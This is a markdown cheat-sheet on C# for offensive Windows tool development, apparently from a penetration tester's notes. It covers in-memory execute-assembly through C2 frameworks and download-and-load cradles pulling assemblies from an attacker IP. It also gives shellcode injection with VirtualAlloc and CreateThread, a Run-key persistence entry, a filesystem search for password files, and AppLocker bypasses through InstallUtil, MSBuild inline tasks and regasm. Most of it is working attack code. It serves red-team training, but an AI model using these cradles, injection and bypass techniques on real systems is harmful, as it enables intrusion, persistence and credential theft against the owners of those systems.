# C# (.NET Offensive Development)

**Tags:** `#csharp` `#dotnet` `#windows` `#tooldev` `#postexploit` `#execute-assembly`

C# is the language of the modern Windows offensive toolkit. Rubeus, SharpHound, Seatbelt, SharpUp, and most GhostPack tools are C#. The `execute-assembly` technique loads .NET assemblies in-memory via Cobalt Strike / Havoc / Sliver, avoiding disk writes. Understanding C# lets you modify these tools, write custom post-exploitation modules, and build LOTL .NET cradles.

**Build:** Visual Studio or `csc.exe` (bundled with .NET) or `dotnet build` (.NET Core)

> [!note]
> Target .NET Framework 4.0+ for maximum compatibility on older Windows targets. .NET Core/5+ requires the runtime to be installed. Build in Release: it turns on compiler optimisation and leaves out the `DEBUG` symbol. The size difference is small.

---

## Compile

```powershell
# Quick compile with csc.exe (Framework)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\csc.exe /out:payload.exe payload.cs

# With references
csc.exe /r:System.DirectoryServices.dll /r:System.DirectoryServices.AccountManagement.dll /out:tool.exe tool.cs
# Also needed: WMI -> /r:System.Management.dll    DPAPI (ProtectedData) -> /r:System.Security.dll

# dotnet CLI (.NET Core/5+)
dotnet new console -n MyTool
dotnet build -c Release
dotnet run

# Build to single exe
dotnet publish -c Release -r win-x64 --self-contained true -p:PublishSingleFile=true

# Cross-compile from Linux (.NET Core/5+ target)
dotnet build -c Release -r win-x64
```

> [!warning] **`csc.exe` in the Framework folder stops at C# 5**
> `$"..."` string interpolation needs C# 6, so the skeleton below fails there with `CS8026`. Use `string.Format("Target: {0}", target)`, or build with the SDK as shown here.

**Build a .NET Framework 4.8 exe on Linux.** The reference assemblies come from NuGet, and `LangVersion` unlocks newer syntax:

```xml
<!-- MyTool.csproj, then: dotnet build -c Release -> bin/Release/net48/MyTool.exe -->
<Project Sdk="Microsoft.NET.Sdk">
  <PropertyGroup>
    <OutputType>Exe</OutputType>
    <TargetFramework>net48</TargetFramework>
    <LangVersion>latest</LangVersion>
  </PropertyGroup>
  <ItemGroup>
    <PackageReference Include="Microsoft.NETFramework.ReferenceAssemblies" Version="1.0.3" PrivateAssets="all" />
  </ItemGroup>
</Project>
```

> [!note] **Lab-checked 2026-12-22** (Kali, SDK 6.0.400, PowerShell 7.6)
> - **Run:** folder walk, hex, MD5, AES (matches `openssl`) and the `EntryPoint.Invoke` argument forms, using a hello-world program.
> - **Compiled for net48, not run:** HTTP, WMI, LDAP, registry and DPAPI calls. C# 5 fails on `$"..."` with `CS8026`.
> - **Checked in source:** Evil-WinRM 4.1 argument handling.
> - **UNTESTED-WINDOWS:** `csc.exe`, the C2 commands, the P/Invoke sample, InstallUtil, MSBuild and regasm.

---

## Execute-Assembly (In-Memory)

```bash
# Cobalt Strike
beacon> execute-assembly /path/to/tool.exe -arg1 -arg2

# Havoc
execute-assembly /path/to/tool.exe args

# Evil-WinRM
*Evil-WinRM* PS> Invoke-Binary /path/to/tool.exe 'arg1, arg2'    # one quoted, comma-separated string

# PowerShell reflection (manual)
$bytes = [IO.File]::ReadAllBytes("C:\Temp\tool.exe")
$assembly = [System.Reflection.Assembly]::Load($bytes)
$assembly.EntryPoint.Invoke($null, @(,[string[]]@("arg1","arg2")))   # the leading comma is required

# Download + load from URL (no disk touch)
$bytes = (New-Object Net.WebClient).DownloadData("http://10.10.14.5/tool.exe")
$assembly = [System.Reflection.Assembly]::Load($bytes)
$assembly.EntryPoint.Invoke($null, @(,[string[]]@()))
```

> [!warning] **`Parameter count mismatch`**
> `Main(string[] args)` takes one parameter: an array. Without the leading comma, PowerShell unrolls that array and passes each string as its own parameter. If `Main()` takes no arguments, use `Invoke($null, $null)`.

---

## Skeleton — Console Tool

```csharp
using System;
using System.Net;
using System.IO;

namespace MyTool {
    class Program {
        static void Main(string[] args) {
            if (args.Length < 1) {
                Console.WriteLine("Usage: MyTool.exe <target>");
                return;
            }
            string target = args[0];
            Console.WriteLine(string.Format("[*] Target: {0}", target));  // C# 5 safe
            // do work
        }
    }
}
```

---

## Network / HTTP

```csharp
using System.Net;
using System.Net.Sockets;    // every using goes at the top of the file
using System.IO;
using System.Text;

// Older Framework builds may not offer TLS 1.2 by default; set it before the first request
ServicePointManager.SecurityProtocol |= SecurityProtocolType.Tls12;

// Simple GET
WebClient wc = new WebClient();
string response = wc.DownloadString("http://10.10.14.5/payload.ps1");

// Download file
wc.DownloadFile("http://10.10.14.5/tool.exe", @"C:\Temp\tool.exe");

// POST
wc.Headers[HttpRequestHeader.ContentType] = "application/x-www-form-urlencoded";
string result = wc.UploadString("http://10.10.14.5/", "user=admin&pass=password");

// HttpWebRequest (more control)
HttpWebRequest req = (HttpWebRequest)WebRequest.Create("http://target/api");
req.Method = "POST";
req.ContentType = "application/json";
req.Headers.Add("Authorization", "Bearer token");
req.ServerCertificateValidationCallback = (a,b,c,d) => true;  // ignore SSL

byte[] body = Encoding.UTF8.GetBytes("{\"key\":\"value\"}");
req.ContentLength = body.Length;
using (Stream s = req.GetRequestStream()) s.Write(body, 0, body.Length);

HttpWebResponse res = (HttpWebResponse)req.GetResponse();
string resp = new StreamReader(res.GetResponseStream()).ReadToEnd();
Console.WriteLine(resp);

// TCP socket (one Read returns only what has arrived; loop until it returns 0 for a full reply)
TcpClient client = new TcpClient("10.10.10.10", 80);
NetworkStream stream = client.GetStream();
byte[] data = Encoding.ASCII.GetBytes("GET / HTTP/1.0\r\n\r\n");
stream.Write(data, 0, data.Length);
byte[] buffer = new byte[4096];
int n = stream.Read(buffer, 0, buffer.Length);
Console.WriteLine(Encoding.ASCII.GetString(buffer, 0, n));
```

---

## Process & System

```csharp
using System.Diagnostics;
using System.Management;      // add reference: System.Management.dll

// Spawn process
Process.Start("cmd.exe", "/c whoami > C:\\Temp\\out.txt");

// Spawn hidden
ProcessStartInfo psi = new ProcessStartInfo {
    FileName = "cmd.exe",
    Arguments = "/c whoami",
    WindowStyle = ProcessWindowStyle.Hidden,
    CreateNoWindow = true,
    UseShellExecute = false,
    RedirectStandardOutput = true
};
Process p = Process.Start(psi);
string output = p.StandardOutput.ReadToEnd();
p.WaitForExit();
Console.WriteLine(output);

// List processes
foreach (Process proc in Process.GetProcesses()) {
    Console.WriteLine($"{proc.Id}\t{proc.ProcessName}");
}

// Kill process
Process.GetProcessById(1234).Kill();

// WMI query
ManagementObjectSearcher searcher = new ManagementObjectSearcher(
    "SELECT * FROM Win32_Service WHERE StartName='LocalSystem'");
foreach (ManagementObject obj in searcher.Get()) {
    Console.WriteLine(obj["Name"] + " - " + obj["PathName"]);
}

// Environment
string path = Environment.GetEnvironmentVariable("PATH");
string user = Environment.UserName;
string domain = Environment.UserDomainName;
string machine = Environment.MachineName;
```

---

## File I/O

```csharp
using System.IO;

// Read
string content = File.ReadAllText(@"C:\file.txt");
string[] lines = File.ReadAllLines(@"C:\file.txt");
byte[] bytes = File.ReadAllBytes(@"C:\file.exe");

// Write
File.WriteAllText(@"C:\out.txt", "content");
File.WriteAllBytes(@"C:\out.exe", bytes);
File.AppendAllText(@"C:\log.txt", "new line\n");

// Enumerate files
foreach (string f in Directory.GetFiles(@"C:\Users", "*.txt", SearchOption.AllDirectories)) {
    Console.WriteLine(f);
}

// Search for creds in files
// Directory.GetFiles(..., AllDirectories) throws at the first folder it can't read and returns
// nothing at all, so walk the tree and skip those folders instead.
static IEnumerable<string> Walk(string root) {      // using System.Collections.Generic;
    var stack = new Stack<string>();
    stack.Push(root);
    while (stack.Count > 0) {
        string dir = stack.Pop();
        string[] files, subs;
        try {
            files = Directory.GetFiles(dir);
            subs  = Directory.GetDirectories(dir);
        }
        catch (UnauthorizedAccessException) { continue; }
        catch (IOException) { continue; }
        foreach (string f in files) yield return f;
        foreach (string d in subs) stack.Push(d);
    }
}

foreach (string f in Walk(@"C:\Users")) {
    try {
        if (new FileInfo(f).Length > 5000000) continue;   // skip large files
        if (File.ReadAllText(f).IndexOf("password", StringComparison.OrdinalIgnoreCase) >= 0)
            Console.WriteLine("[!] " + f);
    } catch { }
}
```

> [!warning] The simple enumeration above has the same problem: point it at a folder you can fully read, or use `Walk`.

---

## Windows API (P/Invoke)

```csharp
using System.Runtime.InteropServices;

// Import WinAPI functions
[DllImport("kernel32.dll", SetLastError = true)]
static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize,
    uint flAllocationType, uint flProtect);

[DllImport("kernel32.dll", SetLastError = true)]
static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize,
    uint flNewProtect, out uint lpflOldProtect);

[DllImport("kernel32.dll")]
static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize,
    IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);

[DllImport("kernel32.dll", SetLastError = true)]
static extern UInt32 WaitForSingleObject(IntPtr hHandle, UInt32 dwMilliseconds);

// Shellcode injection (own process)
static void InjectShellcode(byte[] shellcode) {
    IntPtr mem = VirtualAlloc(IntPtr.Zero, (uint)shellcode.Length,
        0x3000, 0x04);   // MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE
    Marshal.Copy(shellcode, 0, mem, shellcode.Length);
    uint oldProt;
    VirtualProtect(mem, (uint)shellcode.Length, 0x20, out oldProt); // PAGE_EXECUTE_READ
    IntPtr thread = CreateThread(IntPtr.Zero, 0, mem, IntPtr.Zero, 0, IntPtr.Zero);
    WaitForSingleObject(thread, 0xFFFFFFFF);
}
```

---

## Active Directory / LDAP

```csharp
using System.DirectoryServices;
using System.DirectoryServices.AccountManagement;

// LDAP query — direct members of Domain Admins. For nested groups too, use:
//   (memberOf:1.2.840.113556.1.4.1941:=CN=Domain Admins,CN=Users,DC=domain,DC=local)
DirectoryEntry entry = new DirectoryEntry("LDAP://DC=domain,DC=local");
DirectorySearcher searcher = new DirectorySearcher(entry) {
    Filter = "(&(objectCategory=user)(memberOf=CN=Domain Admins,CN=Users,DC=domain,DC=local))"
};
searcher.PageSize = 1000;    // without paging, AD stops at 1000 results by default
searcher.PropertiesToLoad.Add("sAMAccountName");
searcher.PropertiesToLoad.Add("description");
foreach (SearchResult r in searcher.FindAll()) {
    Console.WriteLine(r.Properties["sAMAccountName"][0]);
}

// Check if user is in group
using (PrincipalContext ctx = new PrincipalContext(ContextType.Domain, "domain.local")) {
    UserPrincipal user = UserPrincipal.FindByIdentity(ctx, "username");
    GroupPrincipal group = GroupPrincipal.FindByIdentity(ctx, "Domain Admins");
    Console.WriteLine(user.IsMemberOf(group));
}

// Validate credentials (a wrong password counts as a failed logon: check the lockout policy first)
using (PrincipalContext ctx = new PrincipalContext(ContextType.Domain, "domain.local")) {
    bool valid = ctx.ValidateCredentials("user", "password");
    Console.WriteLine($"Valid: {valid}");
}
```

---

## Registry

```csharp
using Microsoft.Win32;

// Read
string val = (string)Registry.GetValue(
    @"HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion",
    "ProductName", "");
Console.WriteLine(val);

// Write (persistence)
RegistryKey key = Registry.CurrentUser.OpenSubKey(
    @"Software\Microsoft\Windows\CurrentVersion\Run", true);
key.SetValue("Update", @"C:\Temp\payload.exe");

// Delete
key.DeleteValue("Update");

// Enumerate
RegistryKey hklm = Registry.LocalMachine.OpenSubKey(@"SOFTWARE");
foreach (string subkey in hklm.GetSubKeyNames()) {
    Console.WriteLine(subkey);
}
```

---

## Encoding / Crypto

```csharp
using System;
using System.Text;
using System.Security.Cryptography;

// Base64
string encoded = Convert.ToBase64String(Encoding.UTF8.GetBytes("data"));
string decoded = Encoding.UTF8.GetString(Convert.FromBase64String(encoded));

// Hex
string hex = BitConverter.ToString(bytes).Replace("-", "").ToLower();
byte[] fromHex = Convert.FromHexString("deadbeef");  // .NET 5+ only; CS0117 on Framework
// Framework: one byte per two characters (using System.Linq;)
byte[] fromHexFx = Enumerable.Range(0, h.Length / 2)
    .Select(i => Convert.ToByte(h.Substring(i * 2, 2), 16)).ToArray();   // h = "deadbeef"

// MD5
using (MD5 md5 = MD5.Create()) {
    byte[] hash = md5.ComputeHash(Encoding.UTF8.GetBytes("password"));
    Console.WriteLine(BitConverter.ToString(hash).Replace("-","").ToLower());
}

// SHA256
using (SHA256 sha = SHA256.Create()) {
    byte[] hash = sha.ComputeHash(Encoding.UTF8.GetBytes("password"));
    Console.WriteLine(Convert.ToHexString(hash));  // .NET 5+ only; use BitConverter on Framework
}

// AES encrypt
using (Aes aes = Aes.Create()) {
    aes.Key = key;   // 16/24/32 bytes
    aes.IV  = iv;    // 16 bytes
    using (var enc = aes.CreateEncryptor())
    using (var ms = new MemoryStream()) {
        using (var cs = new CryptoStream(ms, enc, CryptoStreamMode.Write))
            cs.Write(plaintext, 0, plaintext.Length);
        byte[] ciphertext = ms.ToArray();
    }
}

// AES decrypt (same key and IV)
using (Aes aes = Aes.Create()) {
    aes.Key = key; aes.IV = iv;
    using (var dec = aes.CreateDecryptor())
        plaintext = dec.TransformFinalBlock(ciphertext, 0, ciphertext.Length);
}

// DPAPI (current user context; reference System.Security.dll)
byte[] encrypted = ProtectedData.Protect(data, null, DataProtectionScope.CurrentUser);
byte[] decrypted = ProtectedData.Unprotect(encrypted, null, DataProtectionScope.CurrentUser);
```

---

## AppLocker / CLM Bypass Execution Hosts

> [!note] **What each host expects**
> - **InstallUtil:** a class that inherits `System.Configuration.Install.Installer` and is marked `[RunInstaller(true)]`. `/U` calls its `Uninstall()` method, not `Main()`, so an ordinary console exe does nothing here. Reference `System.Configuration.Install.dll`.
> - **regasm `/u`:** a public class with a static method marked `[ComUnregisterFunction]`.
> - **MSBuild:** the project file below. The build engine compiles the C# itself.

```batch
rem .NET exe as InstallUtil payload (runs in uninstall context)
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /logtoconsole=false /U payload.exe

rem MSBuild inline task
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\MSBuild.exe payload.csproj

rem regasm / regsvcs
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\regasm.exe /u payload.dll
```

```xml
<!-- payload.csproj — MSBuild inline task -->
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Hello">
    <ClassExample />
  </Target>
  <UsingTask TaskName="ClassExample" TaskFactory="CodeTaskFactory"
    AssemblyFile="C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Code Type="Class" Language="cs"><![CDATA[
        using System;
        using System.Diagnostics;
        using Microsoft.Build.Framework;
        using Microsoft.Build.Utilities;
        public class ClassExample : Task, ITask {
            public override bool Execute() {
                Process.Start("cmd.exe", "/c calc.exe");
                return true;
            }
        }
      ]]></Code>
    </Task>
  </UsingTask>
</Project>
```

---

## Related

- [[Tools/Scripting/Powershell|PowerShell]]: the usual way to load and call .NET from a shell
- [[VBScript]]: Windows scripting without PowerShell
- [[Seatbelt]], [[Snaffler]], [[SharpDPAPI]]: C# tools worth reading for the recon, file-search and DPAPI patterns above

---

*Created: 2026-03-13*
*Updated: 2026-12-22*
*Model: claude-opus-5-6*
